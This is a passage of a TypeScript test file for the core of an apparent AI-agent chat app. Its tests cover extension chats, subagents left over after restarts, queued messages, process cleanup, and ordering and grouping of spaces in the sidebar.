import { usesOf } from './extension-uses.ts'
import { execFileSync, spawn } from 'node:child_process'
import {
  appendFileSync,
  cpSync,
  existsSync,
  mkdtempSync,
  mkdirSync,
  readdirSync,
  readFileSync,
  realpathSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs'
import { homedir, tmpdir } from 'node:os'
import { basename, dirname, join } from 'node:path'
import type { ChatDetail, LimitReached, Extension, ExtensionChat, ExtensionHost, ExtensionSession } from '@kothar/extension-api'
import { Readable } from 'node:stream'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import { createFakeAdapter, FAKE_DEFAULTS, FAKE_MODELS, FAKE_THINKING, type FakeStep } from './adapters/fake.ts'
import { sandboxingMachine } from './adapters/test-machine.ts'
import { openCore, type Core } from './core.ts'
import { BROWSER_LAUNCH_RULES, CHECKOUT_RULES, FILE_RULES, FOLDER_RULES, NO_COMMITS_RULES, PROCESS_RULES, WORKER_END_RULES, WRITE_RULES } from './instructions.ts'
import { KILL_BY_NAME_MESSAGE } from './kill-by-name.ts'
import { ALREADY_RUNNING, LOCK_FILE } from './garage-lock.ts'
import { CUT_OFF_BY_RESTART } from './chat-lifecycle.ts'
import { QUEUE_FILE } from './queue-store.ts'
import { STREAMED_FILE } from './streamed-text.ts'
import { PROCESSES_FILE } from './process-records.ts'
import { openModels, snapLevel, SUMMARY_MODELS } from './models.ts'
import { openModelRoles } from './model-roles.ts'
import { localMachine } from './machine.ts'
import { WINDOW_MAX_CHARS } from './memory.ts'
import {
  ASK_FIRST_COMMANDS,
  bySpaceOrder,
  isUnread,
  DEFAULT_ATTACHMENT_LIMIT,
  LARGE_ATTACHMENT_BYTES,
  LARGE_ATTACHMENTS_TOTAL_BYTES,
  GLOBAL_CONTEXT,
  type AccountChoice,
  type Adapter,
  type ImageInput,
  type ChatEntry,
  type ChatState,
  type CompleteOptions,
  type CoreMessage,
  type EngineEvent,
  type Machine,
  type SessionOptions,
  type SpaceGroup,
  type ThinkingLevel,
  type Upload,
} from './shared.ts'
import { cantPs, cantSandbox, cantWriteTmp, needs } from './test-env.ts'
import { until } from './test-wait.ts'

const TEST_STOP_GRACE_MS = 30
const MAIN: ExtensionChat = { id: 'main', name: 'Main', instructions: 'MAIN ROLE', seesAll: true }
const mainExtension: Extension = { id: 'main-extension', name: 'Main extension', description: '', enabledByDefault: true, chats: [MAIN] }
const at = '2026-11-06T00:00:00.000Z'
const otherModel = FAKE_MODELS.find((m) => m !== FAKE_DEFAULTS.defaultModel)!
const otherThinking = FAKE_THINKING.find((level) => level !== FAKE_DEFAULTS.defaultThinking)!

const textScript: FakeStep[] = [
  { type: 'text.delta', text: 'Hel' },
  { type: 'text.delta', text: 'lo' },
  { type: 'text.completed', text: 'Hello' },
]

const permissionScript: FakeStep[] = [
  { type: 'tool.started', toolId: 't1', name: 'Bash', kind: 'shell', summary: 'touch x', input: { command: 'touch x' } },
  {
    type: 'permission',
    toolId: 't1',
    name: 'Bash',
    kind: 'shell',
    summary: 'touch x',
    input: { command: 'touch x' },
    output: 'created',
  },
  { type: 'text.completed', text: 'Done' },
]

function recording(adapter: Adapter) {
  const calls: {
    options: SessionOptions
    prompt?: string
    images?: ImageInput[]
    interrupted?: boolean
    closed: boolean
  }[] = []
  const wrapped: Adapter = {
    ...adapter,
    start(machine, options, emit) {
      const call: (typeof calls)[number] = { options, closed: false }
      calls.push(call)
      const session = adapter.start(machine, options, emit)
      return {
        ...session,
        prompt(text, images) {
          call.prompt = text
          call.images = images
          session.prompt(text, images)
        },
        interrupt() {
          call.interrupted = true
          session.interrupt()
        },
        close() {
          call.closed = true
          session.close()
        },
      }
    },
  }
  return { adapter: wrapped, calls }
}

let dirs: string[] = []
let cores: Core[] = []

function tempDir() {
  const dir = realpathSync(mkdtempSync(join(tmpdir(), 'kothar-test-')))
  dirs.push(dir)
  return dir
}

function setup(
  source: FakeStep[] | Adapter,
  garage = tempDir(),
  stopGraceMs = TEST_STOP_GRACE_MS,
  extensions: Extension[] = [mainExtension],
) {
  const { adapter, calls } = recording(Array.isArray(source) ? createFakeAdapter(source, 0) : source)
  return { ...open(garage, [adapter], adapter.id, stopGraceMs, [adapter.id], extensions), calls }
}

function open(
  garage: string,
  adapters: Adapter[],
  defaultEngine: string,
  stopGraceMs = TEST_STOP_GRACE_MS,
  enabled = adapters.map((a) => a.id),
  extensions: Extension[] = [mainExtension],
  machine: Machine = sandboxingMachine,
) {
  const core = openCore({ garage, adapters, defaultEngine, machine, stopGraceMs, extensions })
  cores.push(core)
  for (const engine of enabled) core.handle({ type: 'engine.setEnabled', engine, enabled: true }, () => {})
  core.handle({ type: 'workFolder.set', path: join(garage, 'work') }, () => {})
  const messages: CoreMessage[] = []
  core.onMessage((m) => messages.push(m))
  const replies: CoreMessage[] = []
  const handle = (m: Parameters<Core['handle']>[0]) => core.handle(m, (r) => replies.push(r))
  return { core, garage, messages, replies, handle }
}

type NewChatFields = { name?: string; folders?: string[]; files?: string[]; engine?: string }

function createChat(t: ReturnType<typeof open>, fields: NewChatFields = {}) {
  t.handle({ type: 'chat.create', name: 'Chat', ...fields })
  const added = t.messages.findLast((m) => m.type === 'chat.added')
  if (added?.type !== 'chat.added') throw new Error('no chat.added')
  return added.chat
}

function folderChat(t: ReturnType<typeof open>, dir = tempDir()) {
  const chat = createChat(t, { name: basename(dir), folders: [dir] })
  return { ...chat, path: realpathSync(dir) }
}

function stubAdapter(start: Adapter['start']): Adapter {
  return { id: 'stub', detect: async () => ({ installed: true, signedIn: true }), start }
}

// Every file under a folder with its bytes and times, to show nothing there changed.
function snapshot(dir: string): Record<string, string> {
  const out: Record<string, string> = {}
  const walk = (at: string) => {
    for (const entry of readdirSync(at, { withFileTypes: true })) {
      const path = join(at, entry.name)
      if (entry.isDirectory()) walk(path)
      else out[path.slice(dir.length)] = `${statSync(path).mtimeMs} ${readFileSync(path, 'base64')}`
    }
  }
  walk(dir)
  return out
}

const withoutRules = (instructions = '') =>
  instructions
    .split('\n\n')
    .filter((part) => !part.startsWith(WRITE_RULES) && !part.startsWith(FOLDER_RULES) && part !== FILE_RULES && part !== PROCESS_RULES && part !== BROWSER_LAUNCH_RULES && part !== WORKER_END_RULES)
    .join('\n\n')
const chatOf = (core: Core, id: string) => core.chats().find((c) => c.id === id)
const statusOf = (core: Core, id: string) => core.chats().find((p) => p.id === id)?.status
// A worker is removed when its turn ends, so it counts as idle once it's gone.
const settled = (core: Core, id: string) => (statusOf(core, id) ?? 'idle') === 'idle'
const entriesOf = (core: Core, id: string) => core.chats().find((p) => p.id === id)?.entries ?? []
const types = (entries: ChatEntry[]) => entries.map((e) => e.type)
const chatFile = (t: { garage: string }, id: string) => join(t.garage, 'chats', id, 'chat.json')
const rulesOf = (t: { garage: string }, folder: string) =>
  `${WRITE_RULES}\nYour work folder: ${join(t.garage, 'work', folder)}`
const byId = (chats: ChatState[]) => chats.toSorted((a, b) => a.id.localeCompare(b.id))

beforeEach(() => {
  dirs = []
  cores = []
})

afterEach(async () => {
  await Promise.all(cores.map((core) => core.close(true)))
  for (const dir of dirs) rmSync(dir, { recursive: true, force: true })
})

describe('chats', () => {
  const infoOf = (core: Core, id: string) => {
    const { status, entries, draft, queue, ...info } = chatOf(core, id)!
    return info
  }

  it("opens each extension's chat first, permanent and running in the scratch folder with its instructions", async () => {
    const t = setup(textScript)
    const otherExtension: Extension = { ...mainExtension, id: 'other-extension', chats: [{ id: 'side', name: 'Side', instructions: '' }] }
    const both = setup(textScript, tempDir(), TEST_STOP_GRACE_MS, [mainExtension, otherExtension])
    expect(both.core.chats().map((c) => c.id)).toEqual(['main', 'side'])
    expect(t.core.chats()).toEqual([
      expect.objectContaining({ id: 'main', name: MAIN.name, extension: mainExtension.id, engine: 'fake', folders: [], files: [] }),
    ])
    expect(chatOf(t.core, 'main')?.parentId).toBeUndefined()
    t.handle({ type: 'chat.send', chatId: 'main', text: 'hi' })
    await until(() => statusOf(t.core, 'main') === 'idle')
    expect(t.calls[0]?.options.cwd).toBe(join(t.garage, 'work', 'scratch'))
    expect(t.calls[0]?.options.instructions.split('\n\n')[0]).toBe(MAIN.instructions)
    expect(statSync(join(t.garage, 'work', 'scratch')).isDirectory()).toBe(true)
    const log = readFileSync(join(t.garage, 'chats', 'main', 'log.jsonl'), 'utf8')
    expect(log.trim().split('\n')).toHaveLength(4)

    expect(() => t.handle({ type: 'chat.archive', chatId: 'main', archived: true })).toThrow(MAIN.name)
    expect(() => t.handle({ type: 'chat.delete', chatId: 'main' })).toThrow(MAIN.name)
    expect(() => t.handle({ type: 'chat.rename', chatId: 'main', name: 'Mine' })).toThrow(MAIN.name)
    t.core.close()
    expect(entriesOf(setup(textScript, t.garage).core, 'main')).toHaveLength(4)
  })

  it("keeps an extension's chat free of folders, files and its own AGENTS.md, dropping any a garage saved", async () => {
    const garage = tempDir()
    const dir = realpathSync(tempDir())
    const file = join(dir, 'notes.md')
    writeFileSync(file, 'NOTES')
    mkdirSync(join(garage, 'chats', 'main'), { recursive: true })
    const saved = { id: 'main', name: 'Home', folders: [dir], files: [file], engine: 'fake', createdAt: at }
    writeFileSync(join(garage, 'chats', 'main', 'chat.json'), JSON.stringify(saved))
    const t = setup(textScript, garage)
    expect(chatOf(t.core, 'main')).toMatchObject({ name: MAIN.name, folders: [], files: [] })
    const rewritten = JSON.parse(readFileSync(join(garage, 'chats', 'main', 'chat.json'), 'utf8'))
    expect(rewritten).toMatchObject({ name: MAIN.name, folders: [], files: [] })
    for (const [section, path] of [['folders', dir], ['files', file]] as const) {
      expect(() => t.handle({ type: 'context.add', chatId: 'main', section, path })).toThrow(MAIN.name)
    }
    expect(() => t.handle({ type: 'context.write', chatId: 'main', text: 'MINE' } as never)).toThrow()
    expect(existsSync(join(garage, 'chats', 'main', 'AGENTS.md'))).toBe(false)
    t.handle({ type: 'chat.send', chatId: 'main', text: 'hi' })
    await until(() => statusOf(t.core, 'main') === 'idle')
    expect(t.calls[0]?.options.cwd).toBe(join(garage, 'work', 'scratch'))
    expect(t.calls[0]?.options).not.toHaveProperty('extraDirs')
  })

  it("hides an off extension's chat and its subagents, keeping their history, and shows them again once it is on", async () => {
    const first = setup(textScript)
    first.handle({ type: 'chat.send', chatId: 'main', text: 'hi' })
    await until(() => statusOf(first.core, 'main') === 'idle')
    first.core.close()
    mkdirSync(join(first.garage, 'chats', 'sub'), { recursive: true })
    const worker = { id: 'sub', name: 'Sub', parentId: 'main', worker: true, engine: 'fake', createdAt: at }
    writeFileSync(join(first.garage, 'chats', 'sub', 'chat.json'), JSON.stringify(worker))
    const t = setup(textScript, first.garage)
    const space = createChat(t, { name: 'Space' })
    expect(t.core.chats().map((c) => c.id)).toEqual(['main', 'sub', space.id])

    t.handle({ type: 'extension.setEnabled', extensionId: mainExtension.id, enabled: false })
    expect(t.messages.slice(-3)).toEqual([
      { type: 'extension.updated', extension: expect.objectContaining({ id: mainExtension.id, enabled: false }) },
      // Only away, not deleted: a window keeps what's unsent for them.
      { type: 'chat.removed', chatId: 'main', away: true },
      { type: 'chat.removed', chatId: 'sub', away: true },
    ])
    expect(t.core.chats().map((c) => c.id)).toEqual([space.id])
    expect(() => t.handle({ type: 'chat.send', chatId: 'main', text: 'hi' })).toThrow('Unknown chat "main"')
    expect(() => t.handle({ type: 'context.get', chatId: 'sub' })).toThrow('Unknown chat "sub"')
    // The window's own message, held while it was offline, is told in plain words that it waits there.
    const closed = { type: 'chat.refused', error: `“${mainExtension.chats![0]!.name}” can’t be opened just now`, detail: expect.stringContaining('waits in your message box') }
    const refused: CoreMessage[] = []
    t.core.handle({ type: 'chat.send', chatId: 'main', text: 'hi', draft: true }, (m) => refused.push(m))
    expect(refused).toMatchObject([closed])
    expect(readFileSync(join(t.garage, 'chats', 'main', 'log.jsonl'), 'utf8')).toContain('hi')
    t.core.close()

    const reopened = setup(textScript, t.garage)
    expect(reopened.core.chats().map((c) => c.id)).toEqual([space.id])
    reopened.handle({ type: 'extension.setEnabled', extensionId: mainExtension.id, enabled: true })
    expect(reopened.messages.slice(-2).map((m) => m.type === 'chat.added' && m.chat.id)).toEqual(['sub', 'main'])
    expect(reopened.core.chats().map((c) => c.id)).toEqual(['main', ...[space.id, 'sub'].sort()])
    expect(entriesOf(reopened.core, 'main')).toHaveLength(4)
  })

  it('refuses to turn an extension off while its chat or a subagent of it is busy', async () => {
    const t = setup(permissionScript)
    t.handle({ type: 'chat.send', chatId: 'main', text: 'go' })
    await until(() => statusOf(t.core, 'main') === 'waiting')
    expect(() => t.handle({ type: 'extension.setEnabled', extensionId: mainExtension.id, enabled: false })).toThrow(
      `Stop "${MAIN.name}" before turning ${mainExtension.name} off`,
    )
    expect(t.core.extensions()[0]?.enabled).toBe(true)
    expect(chatOf(t.core, 'main')).toBeDefined()
  })

  it('opens with no chats when no extension has one, and makes spaces as usual', () => {
    const t = setup(textScript, tempDir(), TEST_STOP_GRACE_MS, [])
    expect(t.core.chats()).toEqual([])
    expect(createChat(t, { name: 'First' })).toMatchObject({ name: 'First', folders: [] })
  })

  it('refuses two extension chats with one id', () => {
    const twin: Extension = { ...mainExtension, id: 'twin' }
    expect(() => setup(textScript, tempDir(), TEST_STOP_GRACE_MS, [mainExtension, twin])).toThrow(
      'Two extension chats have the id "main"',
    )
  })

  it("always names an extension's chat as its extension does, even in a garage that saved another name", () => {
    for (const old of ['Main', 'Workshop', 'Home']) {
      const garage = tempDir()
      mkdirSync(join(garage, 'chats', 'main'), { recursive: true })
      const saved = { id: 'main', title: old, name: old, engine: 'fake', archived: false, createdAt: at }
      writeFileSync(join(garage, 'chats', 'main', 'chat.json'), JSON.stringify(saved))
      expect(chatOf(setup(textScript, garage).core, 'main')?.name).toBe(MAIN.name)
    }
  })

  it('creates named chats at the top, stored flat in the garage, and keeps their names', async () => {
    const t = setup(textScript)
    const chat = createChat(t, { name: '  Build speed ' })
    expect(chat).toMatchObject({ name: 'Build speed', engine: 'fake', folders: [], files: [] })
    expect(chat).not.toHaveProperty('parentId')
    expect(chat.id).toMatch(/^[0-9a-f]{8}$/)
    expect(JSON.parse(readFileSync(chatFile(t, chat.id), 'utf8'))).toEqual({
      id: chat.id,
      name: 'Build speed',
      folders: [],
      files: [],
      engine: 'fake',
      archived: false,
      createdAt: chat.createdAt,
    })

    t.handle({ type: 'chat.send', chatId: chat.id, text: 'Please look into why the build is slow on CI today' })
    await until(() => statusOf(t.core, chat.id) === 'idle')
    expect(chatOf(t.core, chat.id)?.name).toBe('Build speed')
    expect(t.calls[0]?.options.cwd).toBe(join(t.garage, 'work', chat.id))
    const other = createChat(t, { name: 'Other', parentId: 'main' } as never)
    expect(other).not.toHaveProperty('parentId')

    expect(() => t.handle({ type: 'chat.create', name: '  ' })).toThrow(/name/i)
    expect(() => t.handle({ type: 'chat.create' } as never)).toThrow(/name/i)
    t.core.close()
    expect(byId(setup(textScript, t.garage).core.chats())).toEqual(byId(t.core.chats()))
  })

  it('answers a chat.create that carries a request with why it was refused, to the window that asked alone', () => {
    const t = setup(textScript)
    const replies: CoreMessage[] = []
    const before = t.messages.length
    t.core.handle({ type: 'chat.create', name: 'App', folders: ['/nowhere/at/all'], request: 7 }, (m) => replies.push(m))
    expect(replies).toEqual([{ type: 'error', message: expect.stringContaining('/nowhere/at/all'), request: 7 }])
    expect(t.messages.length).toBe(before)
    // Without one, it's an error like any other.
    expect(() => t.core.handle({ type: 'chat.create', name: 'App', folders: ['/nowhere/at/all'] }, () => {})).toThrow('/nowhere/at/all')
  })

  it('moves named chats saved below another chat to the top, while subagents keep their parent', () => {
    const garage = tempDir()
    const save = (info: { id: string } & Record<string, unknown>) => {
      mkdirSync(join(garage, 'chats', info.id), { recursive: true })
      writeFileSync(join(garage, 'chats', info.id, 'chat.json'), JSON.stringify(info))
    }
    const base = { engine: 'fake', archived: false, createdAt: at }
    save({ id: 'aaaa0001', name: 'Old space', parentId: 'main', ...base })
    save({ id: 'aaaa0002', name: 'Deeper', parentId: 'aaaa0001', ...base })
    save({ id: 'aaaa0003', name: 'Sub', parentId: 'aaaa0001', worker: true, ...base })
    const t = setup(textScript, garage)
    expect(chatOf(t.core, 'aaaa0001')).not.toHaveProperty('parentId')
    expect(chatOf(t.core, 'aaaa0002')).not.toHaveProperty('parentId')
    expect(chatOf(t.core, 'aaaa0003')).toMatchObject({ parentId: 'aaaa0001', worker: true })
    expect(JSON.parse(readFileSync(chatFile(t, 'aaaa0001'), 'utf8'))).not.toHaveProperty('parentId')
  })

  describe('subagents left over from before a restart', () => {
    // A space, and workers below it saved as a quit or crash left them.
    const leftOver = (workers: { id: string; log?: object[]; quiet?: boolean }[], leadLog: object[] = []) => {
      const first = setup(textScript)
      const space = createChat(first, { name: 'Space' })
      first.core.close()
      const dirOf = (id: string) => join(first.garage, 'chats', id)
      for (const { id, log, quiet } of workers) {
        mkdirSync(dirOf(id), { recursive: true })
        const saved = { id, name: `Subagent ${id}`, parentId: space.id, worker: true, engine: 'fake', createdAt: at, ...(quiet && { quiet }) }
        writeFileSync(join(dirOf(id), 'chat.json'), JSON.stringify(saved))
        if (log) writeFileSync(join(dirOf(id), 'log.jsonl'), log.map((e) => JSON.stringify(e) + '\n').join(''))
      }
      appendFileSync(join(dirOf(space.id), 'log.jsonl'), leadLog.map((e) => JSON.stringify(e) + '\n').join(''))
      return { garage: first.garage, space, dirOf }
    }
    const halfway = [
      { at, type: 'user.message', text: 'Go' },
      { at, type: 'turn.started' },
      { at, type: 'text.completed', text: 'Half done' },
    ]
    const queueOf = (t: { core: Core }, id: string) => chatOf(t.core, id)?.queue ?? []

    it('keeps one cut off mid-task, and its report wakes the lead once Kothar resumes', async () => {
      const { garage, space, dirOf } = leftOver([{ id: 'cut', log: halfway }])
      const t = setup(textScript, garage)
      expect(chatOf(t.core, 'cut')).toMatchObject({ status: 'idle', worker: true })
      expect(entriesOf(t.core, 'cut').at(-1)).toMatchObject({ type: 'turn.completed', error: expect.any(String) })
      expect(queueOf(t, space.id)).toMatchObject([
        { text: 'Half done', report: { chatId: 'cut', name: 'Subagent cut', error: CUT_OFF_BY_RESTART } },
      ])
      // Saved with the lead, so a second quit before it runs keeps it.
      expect(JSON.parse(readFileSync(join(dirOf(space.id), QUEUE_FILE), 'utf8'))).toHaveLength(1)
      expect(t.calls).toHaveLength(0)

      t.core.resume()
      await until(() => statusOf(t.core, space.id) === 'idle' && t.calls.length === 1)
      expect(t.calls[0]!.prompt).toContain('Report from subagent "Subagent cut" (cut)')
      expect(t.calls[0]!.prompt).toContain('Half done')
      expect(t.calls[0]!.prompt).toContain('cut off')
      expect(existsSync(join(dirOf(space.id), QUEUE_FILE))).toBe(false)
      // The lead was told its chat is kept, so it's there at every later start, and isn't reported again.
      expect(chatOf(t.core, 'cut')).toBeDefined()
      await t.core.close()
      for (let start = 0; start < 2; start++) {
        const again = setup(textScript, garage)
        expect(chatOf(again.core, 'cut')).toMatchObject({ status: 'idle' })
        expect(entriesOf(again.core, 'cut')).toContainEqual(expect.objectContaining({ type: 'text.completed', text: 'Half done' }))
        expect(queueOf(again, space.id)).toEqual([])
        await again.core.close()
      }
    })

    it('reports a subagent once, even with the clock set back between its last entry and its report', async () => {
      const { garage, space, dirOf } = leftOver([{ id: 'cut', log: halfway }])
      const t = setup(textScript, garage)
      t.core.resume()
      await until(() => statusOf(t.core, space.id) === 'idle' && t.calls.length === 1)
      await t.core.close()
      // The clock went back after the subagent's last entry: its entries now read as later than its lead's report.
      const log = join(dirOf('cut'), 'log.jsonl')
      const ahead = readFileSync(log, 'utf8').trim().split('\n').map((line) => JSON.stringify({ ...JSON.parse(line), at: '2999-01-01T00:00:00.000Z' }))
      writeFileSync(log, ahead.join('\n') + '\n')

      const again = setup(textScript, garage)
      expect(queueOf(again, space.id)).toEqual([])
      expect(entriesOf(again.core, space.id).filter((e) => e.type === 'worker.report')).toHaveLength(1)
    })

    it('reports a subagent again after a restart only if it worked since its report, whatever the clock says', async () => {
      const { garage, space, dirOf } = leftOver([{ id: 'cut', log: halfway }])
      const t = setup(textScript, garage)
      t.core.resume()
      await until(() => statusOf(t.core, space.id) === 'idle' && t.calls.length === 1)
      await t.core.close()
      // It was carried on and cut off again, its entries stamped before its lead's report (the clock went forward).
      const log = join(dirOf('cut'), 'log.jsonl')
      const more = [...halfway.map((e) => ({ ...e, at: '2000-01-01T00:00:00.000Z' }))]
      appendFileSync(log, more.map((e) => JSON.stringify(e) + '\n').join(''))

      const again = setup(textScript, garage)
      expect(chatOf(again.core, 'cut')).toBeDefined()
      expect(queueOf(again, space.id)).toMatchObject([{ report: { chatId: 'cut', error: CUT_OFF_BY_RESTART } }])
    })

    it('keeps one whose report its lead has not read yet, without reporting it twice', async () => {
      const { garage, space } = leftOver([{ id: 'cut', log: halfway }])
      await setup(textScript, garage).core.close()
      const t = setup(textScript, garage)
      expect(chatOf(t.core, 'cut')).toBeDefined()
      expect(queueOf(t, space.id)).toHaveLength(1)
    })

    it('reports one that finished as Kothar quit, as it would have, and removes it', () => {
      const done = [...halfway, { at, type: 'turn.completed' }]
      const { garage, space, dirOf } = leftOver([{ id: 'done', log: done }])
      const t = setup(textScript, garage)
      expect(chatOf(t.core, 'done')).toBeUndefined()
      expect(existsSync(dirOf('done'))).toBe(false)
      expect(queueOf(t, space.id)).toMatchObject([{ text: 'Half done', report: { chatId: 'done', name: 'Subagent done' } }])
      expect(queueOf(t, space.id)[0]!.report).not.toHaveProperty('error')
    })

    it('removes one its lead already has the report of, and a quiet one, with their folders', () => {
      // Logged after Kothar closed the worker's cut-off turn on the start before.
      const report = { at: '2999-01-01T00:00:00.000Z', type: 'worker.report', chatId: 'read', name: 'Subagent read', text: 'ok' }
      const { garage, space, dirOf } = leftOver(
        [
          { id: 'read', log: halfway },
          { id: 'quiet', log: halfway, quiet: true },
          { id: 'fresh' },
        ],
        [{ at, type: 'user.message', text: 'go' }, report, { at: report.at, type: 'turn.started' }, { at: report.at, type: 'turn.completed' }],
      )
      const t = setup(textScript, garage)
      for (const id of ['read', 'quiet']) {
        expect(chatOf(t.core, id)).toBeUndefined()
        expect(existsSync(dirOf(id))).toBe(false)
      }
      expect(queueOf(t, space.id)).toEqual([])
      // One that never started (it waited for a slot) stays with whatever is queued for it.
      expect(chatOf(t.core, 'fresh')).toBeDefined()
    })
  })

  it('stops an engine a crashed Kothar left running, as it opens the garage', async (context) => {
    needs(context, cantPs)
    const garage = tempDir()
    const left = spawn('/bin/sleep', ['30'], { detached: true, stdio: 'ignore' })
    const exited = new Promise((resolve) => left.on('exit', resolve))
    // What the crashed Kothar recorded, under a pid that isn't this process's.
    const record = { pgid: left.pid, command: '/bin/sleep', startedAt: Date.now(), owner: process.pid + 1 }
    writeFileSync(join(garage, PROCESSES_FILE), JSON.stringify([record]))
    setup(textScript, garage)
    await exited
    expect(existsSync(join(garage, PROCESSES_FILE))).toBe(false)
  })

  it('starts with a damaged list of processes, and tells each window an agent may still be running', () => {
    const garage = tempDir()
    writeFileSync(join(garage, PROCESSES_FILE), '[{"pgid": 4')
    const t = setup(textScript, garage)
    expect(t.core.startupProblems()).toEqual([expect.stringContaining("couldn't check whether an agent from last time is still running")])
  })

  describe('queued messages across a restart', () => {
    it('keeps what was queued when Kothar quit, and sends it once Kothar resumes', async () => {
      const t = setup(permissionScript)
      const chat = folderChat(t)
      t.handle({ type: 'chat.send', chatId: chat.id, text: 'first' })
      await until(() => statusOf(t.core, chat.id) === 'waiting')
      t.handle({ type: 'chat.send', chatId: chat.id, text: 'then this' })
      expect(chatOf(t.core, chat.id)?.queue).toMatchObject([{ text: 'then this' }])
      const file = join(t.garage, 'chats', chat.id, QUEUE_FILE)
      expect(JSON.parse(readFileSync(file, 'utf8'))).toMatchObject([{ text: 'then this' }])
      await t.core.close(true)

      const reopened = setup(textScript, t.garage)
      expect(chatOf(reopened.core, chat.id)?.queue).toMatchObject([{ text: 'then this' }])
      expect(reopened.calls).toHaveLength(0)
      reopened.core.resume()
      await until(() => reopened.calls.length === 1 && statusOf(reopened.core, chat.id) === 'idle')
      expect(reopened.calls[0]!.prompt).toContain('then this')
      expect(chatOf(reopened.core, chat.id)?.queue).toEqual([])
      expect(existsSync(file)).toBe(false)
    })

    it('leaves an archived chat\'s queue for when it comes back', async () => {
      const t = setup(textScript)
      const chat = createChat(t, { name: 'Later' })
      const dir = join(t.garage, 'chats', chat.id)
      writeFileSync(join(dir, QUEUE_FILE), JSON.stringify([{ id: 'q1', text: 'hold on' }]))
      t.handle({ type: 'chat.create', name: 'Another' })
      t.handle({ type: 'chat.archive', chatId: chat.id, archived: true })
      await t.core.close()
      const reopened = setup(textScript, t.garage)
      reopened.core.resume()
      expect(reopened.calls).toHaveLength(0)
      expect(chatOf(reopened.core, chat.id)?.queue).toMatchObject([{ id: 'q1', text: 'hold on' }])
    })
  })

  it('renames a chat and saves it', () => {
    const t = setup(textScript)
    const chat = createChat(t, { name: 'Old' })
    t.handle({ type: 'chat.rename', chatId: chat.id, name: ' New name ' })
    expect(t.messages.at(-1)).toEqual({ type: 'chat.updated', chat: { ...infoOf(t.core, chat.id), name: 'New name' } })
    expect(JSON.parse(readFileSync(chatFile(t, chat.id), 'utf8')).name).toBe('New name')
    expect(() => t.handle({ type: 'chat.rename', chatId: chat.id, name: ' ' })).toThrow(/name/i)
    expect(chatOf(t.core, chat.id)?.name).toBe('New name')
  })

  it('moves and pins spaces, and keeps their places across a restart', () => {
    const t = setup(textScript)
    const [a, b, c] = ['A', 'B', 'C'].map((name) => createChat(t, { name })) as [ChatState, ChatState, ChatState]
    const places = (core: Core) =>
      core
        .chats()
        .filter((x) => !x.extension && !x.parentId)
        .sort(bySpaceOrder)
        .map((x) => (x.pinned ? `${x.name}*` : x.name))
    t.handle({ type: 'chat.move', chatId: a.id, pinned: false, index: 0 })
    t.handle({ type: 'chat.move', chatId: b.id, pinned: false, index: 1 })
    t.handle({ type: 'chat.move', chatId: c.id, pinned: false, index: 2 })
    expect(places(t.core)).toEqual(['A', 'B', 'C'])
    t.handle({ type: 'chat.move', chatId: c.id, pinned: false, index: 0 })
    expect(places(t.core)).toEqual(['C', 'A', 'B'])
    t.handle({ type: 'chat.move', chatId: b.id, pinned: true, index: 0 })
    expect(places(t.core)).toEqual(['B*', 'C', 'A'])
    expect(JSON.parse(readFileSync(chatFile(t, b.id), 'utf8'))).toMatchObject({ pinned: true, order: 0 })
    t.handle({ type: 'chat.move', chatId: b.id, pinned: false, index: 0 })
    expect(places(t.core)).toEqual(['B', 'C', 'A'])
    expect(JSON.parse(readFileSync(chatFile(t, b.id), 'utf8'))).not.toHaveProperty('pinned')
    t.handle({ type: 'chat.move', chatId: a.id, pinned: true, index: 5 })
    expect(places(t.core)).toEqual(['A*', 'B', 'C'])
    expect(() => t.handle({ type: 'chat.move', chatId: 'main', pinned: true, index: 0 })).toThrow(/spaces/)
    expect(() => t.handle({ type: 'chat.move', chatId: a.id, pinned: true, index: 0.5 })).toThrow(/number/)
    t.core.close()

    const reopened = setup(textScript, t.garage)
    expect(places(reopened.core)).toEqual(['A*', 'B', 'C'])
    createChat(reopened, { name: 'D' })
    expect(places(reopened.core)).toEqual(['A*', 'D', 'B', 'C'])
  })

  it('groups spaces in the sidebar, keeping groups and places across a restart', () => {
    const t = setup(textScript)
    const [a, b, c, d] = ['A', 'B', 'C', 'D'].map((name) => createChat(t, { name })) as ChatState[] as [
      ChatState,
      ChatState,
      ChatState,
      ChatState,
    ]
    const info = (core: Core, id: string) => core.chats().find((x) => x.id === id)!
    const groupIds = (core: Core) => core.groups().map((g) => g.name)
    // Spaces in each group (or '' for none), by their place.
    const places = (core: Core) => {
      const out: Record<string, string[]> = {}
      for (const x of core.chats().filter((x) => !x.extension && !x.parentId && !x.archived).sort(bySpaceOrder)) {
        const group = x.pinned ? '*' : (core.groups().find((g) => g.id === x.group)?.name ?? '')
        ;(out[group] ??= []).push(x.name)
      }
      return out
    }
    for (const [i, x] of [a, b, c, d].entries()) t.handle({ type: 'chat.move', chatId: x.id, pinned: false, index: i })

    t.handle({ type: 'group.create', name: ' Work ', chatId: b.id })
    expect(groupIds(t.core)).toEqual(['Work'])
    const work = t.core.groups()[0]!
    expect(t.messages).toContainEqual({ type: 'groups.updated', groups: [work] })
    expect(JSON.parse(readFileSync(join(t.garage, 'groups.json'), 'utf8'))).toEqual({ groups: [work] })
    expect(info(t.core, b.id).group).toBe(work.id)
    t.handle({ type: 'chat.move', chatId: d.id, pinned: false, index: 0, group: work.id })
    expect(places(t.core)).toEqual({ Work: ['D', 'B'], '': ['A', 'C'] })
    // Moves within a group keep to it.
    t.handle({ type: 'chat.move', chatId: b.id, pinned: false, index: 0 })
    expect(places(t.core)).toEqual({ Work: ['B', 'D'], '': ['A', 'C'] })

    t.handle({ type: 'group.create', name: 'Play' })
    const play = t.core.groups()[1]!
    t.handle({ type: 'group.move', groupId: play.id, index: 0 })
    expect(groupIds(t.core)).toEqual(['Play', 'Work'])
    t.handle({ type: 'group.rename', groupId: play.id, name: 'Fun' })
    expect(groupIds(t.core)).toEqual(['Fun', 'Work'])
    expect(() => t.handle({ type: 'group.rename', groupId: play.id, name: '  ' })).toThrow(/name/)
    expect(() => t.handle({ type: 'group.rename', groupId: 'nope', name: 'X' })).toThrow(/group/)
    expect(() => t.handle({ type: 'chat.move', chatId: a.id, pinned: false, index: 0, group: 'nope' })).toThrow(/group/)
    expect(() => t.handle({ type: 'group.create', name: 'X', chatId: 'main' })).toThrow(/spaces/)
    expect(groupIds(t.core)).toEqual(['Fun', 'Work'])

    // Pinned spaces sit in Pinned and keep their group, going back into it when unpinned.
    t.handle({ type: 'chat.move', chatId: d.id, pinned: true, index: 0 })
